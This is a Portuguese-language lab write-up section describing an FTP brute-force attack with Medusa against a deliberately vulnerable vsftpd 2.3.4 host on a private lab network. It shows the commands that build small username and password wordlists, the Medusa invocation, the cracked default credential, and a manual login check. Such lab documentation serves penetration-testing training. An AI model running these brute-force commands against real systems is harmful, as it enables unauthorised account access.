# 2. Cenário 1: Força Bruta em FTP com Medusa

## Criação das Wordlists
Para os testes iniciais em ambiente controlado, foram criadas duas wordlists simples diretamente pelo terminal:

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

- [`wordlists/users.txt`](../wordlists/users.txt)
- [`wordlists/pass.txt`](../wordlists/pass.txt)

## Execução do Ataque com Medusa
O ataque de força bruta foi direcionado à porta `21/tcp` (`vsftpd 2.3.4`) utilizando o módulo `ftp` do Medusa com 6 threads simultâneas (`-t 6`):

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

### Resultado Obtido
```text
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

## Validação do Acesso
Após a descoberta da credencial, a autenticação foi validada manualmente via cliente `ftp`:

```bash
ftp 192.168.56.101
```
Informando o usuário `msfadmin` e a senha `msfadmin`, o servidor retornou `230 Login successful.` e abriu o prompt interativo `ftp>`.

![Ataque FTP com Medusa e validação](../images/02-medusa-ftp.jpg)
